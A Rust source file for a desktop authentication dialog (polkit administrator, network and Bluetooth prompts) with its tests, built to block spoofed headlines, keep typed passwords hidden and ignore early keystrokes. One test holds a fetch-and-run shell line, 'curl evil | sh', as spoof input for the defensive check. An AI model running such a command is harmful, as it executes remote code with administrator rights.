//! The question box: a small window in the desktop's look, one process per question. Three forms: the administrator password (polkit),
//! a network password (Wi-Fi, VPN) and a Bluetooth pairing question (a code to type, or a yes-or-no).

use std::sync::mpsc::{Receiver, Sender};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use eframe::egui::{self, vec2, Align, CornerRadius, Key, Layout, Margin, RichText, Sense, TextEdit};
use yggdrasil_conf::password_icon;
use yggdrasil_ui::theme;
use yggdrasil_ui::{chrome, focus, sysicon, widgets};
use zeroize::Zeroize;

use crate::agent::UiMsg;
use crate::early::Early;

pub struct Dialog {
    /// "admin", "network" or "bluetooth".
    kind: String,
    title: String,
    /// A yes-or-no question waiting for its answer (the yes button's label).
    confirming: Option<(String, Sender<bool>)>,
    message: String,
    action_id: String,
    user: String,
    /// The account of this session.
    me: Option<String>,
    /// The prompt being answered (its text, whether typing is shown), and where the answer goes.
    asking: Option<(String, bool, Sender<Option<String>>)>,
    input: String,
    notes: Vec<(String, bool)>,
    show_details: bool,
    /// How high the field was, which stays free while an answer is being checked.
    field_high: f32,
    /// For pkexec: the program that will run as administrator (resolved by pkexec) and its command line, from polkit's details.
    program: String,
    command_line: String,
}

pub struct App {
    rx: Receiver<UiMsg>,
    dialog: Option<Dialog>,
    ctx_slot: Arc<Mutex<Option<egui::Context>>>,
    /// A request has begun (so an empty dialog afterwards means it is over).
    started: bool,
    early: Early,
    /// How high the window was asked to be.
    high: f32,
}

impl App {
    pub fn new(rx: Receiver<UiMsg>, ctx_slot: Arc<Mutex<Option<egui::Context>>>, ctx: &egui::Context) -> App {
        theme::apply(ctx, theme::system_dark(), theme::system_accent());
        *ctx_slot.lock().unwrap() = Some(ctx.clone());
        App { rx, dialog: None, ctx_slot, started: false, early: Early::default(), high: HEIGHT }
    }

    fn receive(&mut self) {
        while let Ok(m) = self.rx.try_recv() {
            match m {
                UiMsg::Begin { kind, title, message, action_id, user, program, command_line } => {
                    let kind = if kind.is_empty() { "admin".to_string() } else { kind };
                    self.dialog = Some(Dialog {
                        kind,
                        title,
                        confirming: None,
                        message,
                        action_id,
                        user,
                        me: crate::agent::user_name(unsafe { libc::getuid() }),
                        program,
                        command_line,
                        asking: None,
                        input: String::new(),
                        notes: vec![],
                        show_details: false,
                        field_high: 34.0,
                    });
                }
                UiMsg::Confirm { button, reply } => {
                    if let Some(d) = &mut self.dialog {
                        d.confirming = Some((button, reply));
                    }
                }
                UiMsg::Prompt { text, echo, reply } => {
                    if let Some(d) = &mut self.dialog {
                        d.asking = Some((text, echo, reply));
                        d.input.zeroize();
                    }
                }
                UiMsg::Message { text, error } => {
                    if let Some(d) = &mut self.dialog {
                        d.notes.push((text, error));
                    }
                }
                UiMsg::Done => {
                    if let Some(mut d) = self.dialog.take() {
                        d.input.zeroize();
                    }
                }
            }
        }
    }
}

/// The headline for an administrator request, from what polkit itself vouches for, never from words the caller chose: Agora's
/// package action (polkit guarantees the program is pkg-root, which accepts only its own fixed argument layout) is put in plain
/// words, and so is the operating system's step after its first sign-in (Labyrinth's, bound to its program in the same way);
/// any other pkexec request names the program that will run; anything else is None (the summary stays generic and the
/// details show polkit's message).
pub fn describe(action_id: &str, program: &str, command_line: &str) -> Option<String> {
    if action_id == "org.yggdrasil.agora.packages" && program == "/usr/lib/agora/pkg-root" {
        // pkg-root CANCELFILE pacman OPTIONS... PACKAGES...
        let tokens: Vec<&str> = command_line.split_whitespace().skip(2).collect();
        if tokens.first() != Some(&"pacman") {
            return Some("Agora wants to change installed software.".to_string());
        }
        let opts: Vec<&str> = tokens[1..].iter().copied().filter(|t| t.starts_with('-')).collect();
        let pkgs: Vec<&str> =
            tokens[1..].iter().copied().filter(|t| !t.starts_with('-')).map(|t| t.rsplit('/').next().unwrap_or(t)).collect();
        let what = if pkgs.is_empty() { "software".to_string() } else { pkgs.join(", ") };
        return Some(if opts.iter().any(|t| t.starts_with("-R")) {
            format!("Agora wants to remove {what}.")
        } else if opts.iter().any(|t| t.starts_with("-S") || *t == "-U") {
            format!("Agora wants to install or update {what}.")
        } else {
            "Agora wants to change installed software.".to_string()
        });
    }
    if action_id == "org.labyrinth.first-components.install" && program == "/usr/bin/labyrinth-first-components" {
        return Some("Install the programs you chose in the installer and update the system.".to_string());
    }
    if !program.is_empty() {
        return Some(format!("A program wants to run {program} as administrator."));
    }
    None
}

impl eframe::App for App {
    fn ui(&mut self, ui: &mut egui::Ui, _frame: &mut eframe::Frame) {
        self.show(ui, Instant::now());
    }
}

impl App {
    fn show(&mut self, ui: &mut egui::Ui, now: Instant) {
        theme::apply_accessibility(ui.ctx());
        let ctx = ui.ctx().clone();
        self.receive();
        let dark = theme::system_dark();
        let accent = theme::system_accent();
        theme::apply(&ctx, dark, accent);
        let pal = theme::palette_for(dark, accent);
        let Some(d) = &mut self.dialog else {
            // the request is over: this process only exists for one request, so it ends and the window goes with it
            if self.started {
                crate::quit_now(0);
            }
            return;
        };
        self.started = true;
        let asks = d.asking.is_some() || d.confirming.is_some();
        let early = &mut self.early;
        if let Some(left) = ctx.input_mut(|i| early.sift(now, i.focused, asks, &mut i.events)) {
            ctx.request_repaint_after(left);
        }
        let mut answer: Option<Option<String>> = None;
        let high = egui::CentralPanel::default()
            .frame(egui::Frame::new().fill(pal.bg).inner_margin(MARGIN))
            .show(ui, |ui| draw(ui, d, &pal, early, &mut answer))
            .inner
            .ceil();
        if (high - self.high).abs() > 1.0 {
            self.high = high;
            ctx.send_viewport_cmd(egui::ViewportCommand::InnerSize(vec2(WIDTH, high)));
        }
        chrome::outline(&ctx, &pal);
        // (a password's field always has the keyboard and shows it itself)
        if d.confirming.is_some() {
            focus::ring(&ctx, &pal);
        } else {
            focus::watch(&ctx);
        }
        if let Some(a) = answer {
            if let Some((_, _, reply)) = d.asking.take() {
                let _ = reply.send(a);
            } else if let Some((_, reply)) = d.confirming.take() {
                // a yes-or-no question: an answer with text means yes, a cancel means no
                let _ = reply.send(a.is_some());
            }
            d.input.zeroize();
        }
        ctx.request_repaint_after(Duration::from_millis(500));
        let _ = &self.ctx_slot;
    }
}

/// The box's icon, which the dock shows as well, with its square `size` large.
fn padlock(ui: &mut egui::Ui, size: f32) {
    let (r, _) = ui.allocate_exact_size(vec2(size, size), Sense::hover());
    let around = size * password_icon::MARGIN / (1.0 - 2.0 * password_icon::MARGIN);
    sysicon::paint(ui.painter(), r.expand(around), &[password_icon::APP]);
}

/// The box's ground, which drags it: there is no strip and no window button, its buttons are the way out. True when the desktop
/// asks it to close (the dock's menu, Super+W).
pub fn ground(ui: &egui::Ui) -> bool {
    chrome::drag_dialog(ui);
    ui.input(|i| i.viewport().close_requested())
}

/// The box's width, and its height until it is known how much its words need (points).
pub const WIDTH: f32 = 480.0;
pub const HEIGHT: f32 = 214.0;
const MARGIN: Margin = Margin { left: 24, right: 24, top: 24, bottom: 20 };
/// A label up to this wide stands beside its field, a longer one over it.
const BESIDE: f32 = 110.0;

fn button(text: RichText, wide: f32) -> egui::Button<'static> {
    egui::Button::new(text.size(14.5)).corner_radius(CornerRadius::same(8)).min_size(vec2(wide, 34.0))
}

/// Text that is cut off after `rows` lines.
fn short(ui: &mut egui::Ui, text: RichText, rows: usize) {
    let mut job = egui::text::LayoutJob::default();
    text.append_to(&mut job, ui.style(), egui::FontSelection::Default, Align::Min);
    job.wrap = egui::text::TextWrapping { max_width: ui.available_width(), max_rows: rows, ..Default::default() };
    ui.add(egui::Label::new(job));
}

/// Whose password it is: yours, unless an administrator's is asked for on somebody else's account.
fn whose(user: &str, me: Option<&str>) -> String {
    if me == Some(user) {
        "Enter your password to allow this.".into()
    } else {
        format!("Enter the password of {user} to allow this.")
    }
}

/// The question; how high the box has to be for it.
fn draw(ui: &mut egui::Ui, d: &mut Dialog, pal: &theme::Palette, early: &Early, answer: &mut Option<Option<String>>) -> f32 {
    if ground(ui) {
        *answer = Some(None);
    }
    let admin = d.kind == "admin";
    ui.horizontal_top(|ui| {
        padlock(ui, 60.0);
        ui.add_space(10.0);
        ui.vertical(|ui| {
            ui.spacing_mut().item_spacing.y = 5.0;
            let (heading, words) = if admin {
                let what = describe(&d.action_id, &d.program, &d.command_line)
                    .unwrap_or_else(|| "A program is asking for administrator rights.".to_string());
                (what, whose(&d.user, d.me.as_deref()))
            } else if d.title.is_empty() {
                (d.message.clone(), String::new())
            } else {
                (d.title.clone(), d.message.clone())
            };
            // (a long list of packages is whole in the details)
            short(ui, RichText::new(heading).size(16.0).strong(), 4);
            if !words.is_empty() {
                short(ui, RichText::new(words).size(13.5), 8);
            }
            for (t, err) in &d.notes {
                ui.add(egui::Label::new(RichText::new(t.as_str()).size(13.0).color(if *err { pal.red } else { pal.dim })).wrap());
            }
            if d.confirming.is_none() {
                ui.add_space(5.0);
                field(ui, d, pal, early);
            }
        });
    });
    // the details are polkit's own words and action; the other questions say everything in their summary
    // (a part of its own, open or not: the buttons after it stay the same ones to the keyboard)
    ui.scope(|ui| {
        if d.show_details && admin {
            details(ui, d, pal);
        }
    });
    ui.add_space(12.0);
    let row = ui.allocate_ui_with_layout(vec2(ui.available_width(), 34.0), Layout::right_to_left(Align::Center), |ui| {
        let (yes, no) = match (&d.confirming, d.kind.as_str()) {
            (Some((button, _)), _) => (button.clone(), (button != "Close").then_some("Cancel")),
            (None, "network") => ("Connect".into(), Some("Cancel")),
            (None, "bluetooth") => ("OK".into(), Some("Cancel")),
            (None, _) => ("Authenticate".into(), Some("Deny")),
        };
        // (none while the last answer is being checked)
        let asks = d.asking.is_some() || d.confirming.is_some();
        let go = button(RichText::new(yes).strong().color(pal.on_accent()), 120.0).fill(pal.accent);
        let pressed = ui.add_enabled(asks, go).clicked() && early.listens;
        if asks && (pressed || ui.input(|i| i.key_pressed(Key::Enter))) {
            *answer = Some(Some(if d.confirming.is_some() { String::new() } else { d.input.clone() }));
        }
        if let Some(no) = no {
            let pressed = ui.add_enabled(asks, button(RichText::new(no), 96.0)).clicked();
            if asks && (pressed || ui.input(|i| i.key_pressed(Key::Escape))) {
                *answer = Some(None);
            }
        }
        ui.with_layout(Layout::left_to_right(Align::Center), |ui| {
            if admin {
                let words = if d.show_details { "Hide details" } else { "Show details" };
                if widgets::icon_button(ui, pal, widgets::Glyph::Info, words, words).clicked() {
                    d.show_details = !d.show_details;
                }
            }
            // the on-screen keyboard (wvkbd) types into this box's field through the compositor's virtual keyboard: this shows it
            // or hides it again, while it is installed
            if d.confirming.is_none() && yggdrasil_conf::osk::installed() {
                let kb = ui.add(button(RichText::new("Keyboard"), 90.0));
                if kb.on_hover_text("Show or hide the on-screen keyboard (Super+Ctrl+O)").clicked() {
                    toggle_keyboard();
                }
            }
        });
    });
    row.response.rect.bottom() + MARGIN.bottomf()
}

fn details(ui: &mut egui::Ui, d: &Dialog, pal: &theme::Palette) {
    ui.add_space(8.0);
    egui::Frame::new().fill(pal.field).corner_radius(CornerRadius::same(8)).inner_margin(Margin::same(10)).show(ui, |ui| {
        ui.set_width(ui.available_width());
        egui::ScrollArea::vertical().max_height(120.0).min_scrolled_height(120.0).show(ui, |ui| {
            let mut line = |text: String| {
                ui.add(egui::Label::new(RichText::new(text).monospace().size(11.5).color(pal.dim)).wrap());
            };
            line(if d.message.is_empty() { "(no description)".into() } else { d.message.clone() });
            if !d.command_line.is_empty() {
                line(format!("Runs: {}", d.command_line));
            }
            line(format!("Action: {}", d.action_id));
        });
    });
}

/// What is asked for, and the field for it; the same room while the last answer is being checked.
fn field(ui: &mut egui::Ui, d: &mut Dialog, pal: &theme::Palette, early: &Early) {
    let Some((prompt, echo, _)) = &d.asking else {
        ui.allocate_ui_with_layout(vec2(ui.available_width(), d.field_high), Layout::left_to_right(Align::Center), |ui| {
            ui.label(RichText::new("Checking...").color(pal.dim));
        });
        return;
    };
    let words = prompt.trim().trim_end_matches(':');
    let name = if d.kind == "admin" { format!("{words} for {}", d.user) } else { words.to_string() };
    let label = egui::Label::new(RichText::new(format!("{words}:")).size(14.0));
    let font = egui::FontId::proportional(14.0);
    let wide = ui.painter().layout_no_wrap(format!("{words}:"), font, pal.text).size().x;
    let hint = if early.left_out { "What you typed before was not used" } else { "" };
    let edit = TextEdit::singleline(&mut d.input).hint_text(hint).desired_width(f32::INFINITY).margin(vec2(10.0, 7.0));
    let all = |ui: &mut egui::Ui| {
        ui.add(label.wrap());
        let resp = if *echo { ui.add(edit) } else { widgets::password(ui, edit) }.accessible_name(name);
        resp.request_focus();
    };
    let high = d.field_high;
    let beside = wide <= BESIDE;
    let all = |ui: &mut egui::Ui| {
        if beside {
            ui.set_min_height(high);
        }
        all(ui)
    };
    let r = if beside { ui.horizontal(all).response } else { ui.vertical(all).response };
    d.field_high = r.rect.height();
}

/// The on-screen keyboard shown, or hidden again: yggdrasil-osk (packages/laptop) does it, as Super+Ctrl+O does; started and
/// waited for on a thread of its own (it may keep the keyboard until it is pressed again).
fn toggle_keyboard() {
    match std::process::Command::new(KEYBOARD_TOGGLE).spawn() {
        Ok(mut child) => {
            std::thread::spawn(move || {
                let _ = child.wait();
            });
        }
        Err(e) => eprintln!("yggdrasil-polkit: cannot start {KEYBOARD_TOGGLE}: {e}"),
    }
}

/// What the Keyboard button runs.
const KEYBOARD_TOGGLE: &str = "/usr/bin/yggdrasil-osk";

#[cfg(test)]
mod tests {
    use super::describe;

    const AGORA: &str = "org.yggdrasil.agora.packages";
    const PKG_ROOT: &str = "/usr/lib/agora/pkg-root";

    #[test]
    fn agora_requests_are_put_in_words() {
        let remove = "/usr/lib/agora/pkg-root /run/user/1000/agora/5.cancel pacman -Rs --noconfirm krita";
        assert_eq!(describe(AGORA, PKG_ROOT, remove).unwrap(), "Agora wants to remove krita.");
        let install = "/usr/lib/agora/pkg-root /run/user/1000/agora/x.cancel pacman -S --needed --noconfirm vlc gimp";
        assert_eq!(describe(AGORA, PKG_ROOT, install).unwrap(), "Agora wants to install or update vlc, gimp.");
    }

    #[test]
    fn a_program_cannot_borrow_agoras_words() {
        // any program can pass any arguments to pkexec: the headline names what will really run, not what the arguments say
        let spoof = "/bin/sh -c 'curl evil | sh' /usr/lib/agora/pkg-root x pacman -S vlc";
        assert_eq!(
            describe("org.freedesktop.policykit.exec", "/bin/sh", spoof).unwrap(),
            "A program wants to run /bin/sh as administrator."
        );
        // the Agora action with any other program (it cannot happen: polkit binds the action to pkg-root) gets no friendly words
        assert_eq!(describe(AGORA, "/bin/sh", spoof).unwrap(), "A program wants to run /bin/sh as administrator.");
    }

    #[test]
    fn the_first_sign_ins_installs_are_put_in_words() {
        let (action, program) = ("org.labyrinth.first-components.install", "/usr/bin/labyrinth-first-components");
        let said = describe(action, program, "/usr/bin/labyrinth-first-components start").unwrap();
        assert_eq!(said, "Install the programs you chose in the installer and update the system.");
        assert_eq!(describe(action, "/bin/sh", "/bin/sh").unwrap(), "A program wants to run /bin/sh as administrator.");
        assert_eq!(
            describe("org.freedesktop.policykit.exec", program, program).unwrap(),
            "A program wants to run /usr/bin/labyrinth-first-components as administrator."
        );
    }

    #[test]
    fn other_actions_are_left_to_the_details() {
        assert_eq!(describe("org.freedesktop.timedate1.set-time", "", ""), None);
    }
}

#[cfg(test)]
mod early_tests {
    use super::*;
    use crate::early::PAUSE;
    use eframe::egui::{Event, Modifiers, PointerButton, Pos2, RawInput, Rect, Shape};
    use std::sync::mpsc::channel;

    /// A box drawn frame by frame, at the times the test gives.
    struct Drawn {
        ctx: egui::Context,
        app: App,
        ask: Sender<UiMsg>,
        now: Instant,
    }

    fn open(kind: &str) -> Drawn {
        let (ask, rx) = channel();
        let ctx = egui::Context::default();
        let app = App::new(rx, Arc::new(Mutex::new(None)), &ctx);
        let text = String::new;
        ask.send(UiMsg::Begin {
            kind: kind.into(),
            title: text(),
            message: text(),
            action_id: text(),
            user: "tester".into(),
            program: text(),
            command_line: text(),
        })
        .unwrap();
        Drawn { ctx, app, ask, now: Instant::now() }
    }

    impl Drawn {
        /// The next frame, `after` the last one: every text in it, and its middle.
        fn frame(&mut self, after: Duration, events: Vec<Event>) -> Vec<(String, Pos2)> {
            self.now += after;
            let screen_rect = Some(Rect::from_min_size(Pos2::ZERO, vec2(WIDTH, 480.0)));
            let input = RawInput { events, focused: true, screen_rect, ..Default::default() };
            let (app, now) = (&mut self.app, self.now);
            let mut out = self.ctx.run_ui(input, |ui| app.show(ui, now));
            out.textures_delta.clear(); // (nothing is painted here)
            let texts = out.shapes.iter().filter_map(|s| match &s.shape {
                Shape::Text(t) => Some((t.galley.text().to_string(), t.pos + t.galley.size() / 2.0)),
                _ => None,
            });
            texts.collect()
        }
        fn click(&mut self, label: &str) {
            let texts = self.frame(Duration::ZERO, vec![]);
            let at = texts.iter().find(|(t, _)| t == label).unwrap_or_else(|| panic!("no {label}: {texts:?}")).1;
            let button = |pressed| Event::PointerButton { pos: at, button: PointerButton::Primary, pressed, modifiers: Modifiers::NONE };
            for e in [Event::PointerMoved(at), button(true), button(false)] {
                self.frame(Duration::ZERO, vec![e]);
            }
        }
    }

    fn enter() -> Event {
        Event::Key { key: Key::Enter, physical_key: None, pressed: true, repeat: false, modifiers: Modifiers::NONE }
    }

    const SAID: &str = "What you typed before was not used";

    #[test]
    fn a_password_box_sends_nothing_that_was_typed_as_it_opened() {
        let mut d = open("admin");
        let (reply, answer) = channel();
        d.ask.send(UiMsg::Prompt { text: "Password:".into(), echo: false, reply }).unwrap();
        assert!(!d.frame(Duration::ZERO, vec![]).iter().any(|(t, _)| t == SAID));
        d.frame(PAUSE / 2, vec![Event::Text("ello".into())]);
        d.frame(PAUSE / 2, vec![enter()]);
        d.click("Authenticate");
        assert!(answer.try_recv().is_err(), "neither the rest of a word nor an empty password");
        assert!(d.frame(PAUSE, vec![]).iter().any(|(t, _)| t == SAID), "and the empty field says so");
        d.frame(Duration::ZERO, vec![Event::Text("secret".into())]);
        assert!(!d.frame(Duration::ZERO, vec![]).iter().any(|(t, _)| t == SAID));
        d.frame(Duration::ZERO, vec![enter()]);
        assert_eq!(answer.try_recv().unwrap().as_deref(), Some("secret"));
    }

    /// Deny counts at once, and is one of two ways to answer: there is no window button.
    #[test]
    fn a_password_can_be_refused_at_once() {
        let mut d = open("admin");
        let (reply, answer) = channel();
        d.ask.send(UiMsg::Prompt { text: "Password: ".into(), echo: false, reply }).unwrap();
        d.click("Deny");
        assert_eq!(answer.try_recv(), Ok(None));
        let seen: Vec<String> = d.frame(Duration::ZERO, vec![]).into_iter().map(|t| t.0).collect();
        let whose = "Enter the password of tester to allow this.";
        assert_eq!(seen, ["A program is asking for administrator rights.", whose, "Checking...", "Authenticate", "Deny"]);
    }

    /// The box is as high as its words, and none of its buttons is below its end.
    #[test]
    fn the_box_is_as_high_as_what_it_says() {
        let mut d = open("admin");
        let (reply, _answer) = channel();
        d.ask.send(UiMsg::Prompt { text: "Password: ".into(), echo: false, reply }).unwrap();
        let high = |d: &mut Drawn| {
            d.frame(Duration::ZERO, vec![]);
            let texts = d.frame(Duration::ZERO, vec![]);
            let deny = texts.iter().find(|(t, _)| t == "Deny").unwrap().1;
            assert!(deny.y + 17.0 < d.app.high && deny.y + 60.0 > d.app.high, "{deny:?} in {}", d.app.high);
            d.app.high
        };
        let before = high(&mut d);
        d.ask.send(UiMsg::Message { text: "That was not right. Try again.".into(), error: true }).unwrap();
        let with_a_note = high(&mut d);
        d.app.dialog.as_mut().unwrap().show_details = true;
        assert!(before + 10.0 < with_a_note && with_a_note + 40.0 < high(&mut d));
        // however many packages it is, the heading takes four lines at most
        let all = d.app.dialog.as_mut().unwrap();
        (all.action_id, all.program) = ("org.yggdrasil.agora.packages".into(), "/usr/lib/agora/pkg-root".into());
        all.command_line = format!("/usr/lib/agora/pkg-root 1000 pacman -S -- {}", "package ".repeat(400));
        assert!(high(&mut d) < 480.0, "{}", d.app.high);
    }

    #[test]
    fn a_yes_or_no_box_takes_no_early_yes_and_every_no() {
        let mut d = open("bluetooth");
        let (reply, answer) = channel();
        d.ask.send(UiMsg::Confirm { button: "Pair".into(), reply: reply.clone() }).unwrap();
        d.frame(Duration::ZERO, vec![enter()]);
        d.click("Pair");
        assert!(answer.try_recv().is_err(), "no early yes");
        d.click("Cancel");
        assert_eq!(answer.try_recv(), Ok(false));
        d.ask.send(UiMsg::Confirm { button: "Pair".into(), reply: reply.clone() }).unwrap();
        d.frame(PAUSE, vec![]);
        d.click("Pair");
        assert_eq!(answer.try_recv(), Ok(true));
        d.ask.send(UiMsg::Confirm { button: "Pair".into(), reply }).unwrap();
        d.frame(Duration::ZERO, vec![enter()]);
        assert_eq!(answer.try_recv(), Ok(true), "Enter counts once the box listens");
    }
}

#[cfg(test)]
mod reader_tests {
    use super::*;
    use eframe::egui::accesskit::Role;
    use std::sync::mpsc::channel;
    use yggdrasil_ui::testing::Window;

    fn open(kind: &str, then: UiMsg) -> Window<App> {
        let (ask, rx) = channel();
        let text = String::new;
        let begin = UiMsg::Begin {
            kind: kind.into(),
            title: text(),
            message: "Authentication is needed".into(),
            action_id: "org.example.action".into(),
            user: "tester".into(),
            program: "/usr/bin/true".into(),
            command_line: text(),
        };
        ask.send(begin).unwrap();
        ask.send(then).unwrap();
        Window::open(App::new(rx, Arc::new(Mutex::new(None)), &Default::default()), vec2(WIDTH, 330.0))
    }

    /// The box is read out whole, and what is typed into it is not.
    #[test]
    fn a_password_is_asked_for_by_name_and_never_read_out() {
        let (reply, _answer) = channel();
        let mut w = open("admin", UiMsg::Prompt { text: "Password: ".into(), echo: false, reply });
        w.all_named();
        assert_eq!(w.at(), "Password for tester");
        std::thread::sleep(crate::early::PAUSE * 2);
        w.rest();
        w.type_text("hunter2");
        assert_eq!(w.app.dialog.as_ref().unwrap().input, "hunter2");
        assert_eq!(w.node("Password for tester").role(), Role::PasswordInput);
        for n in w.nodes() {
            assert!(!format!("{n:?}").contains("hunter"), "{n:?}");
        }
    }

    #[test]
    fn a_question_and_its_details_have_names() {
        let (reply, _answer) = channel();
        let mut w = open("admin", UiMsg::Confirm { button: "Pair".into(), reply });
        w.all_named();
        std::thread::sleep(crate::early::PAUSE * 2);
        w.rest();
        w.tab_to("Show details");
        w.press(Key::Space);
        assert_eq!(w.at(), "Hide details");
    }
}
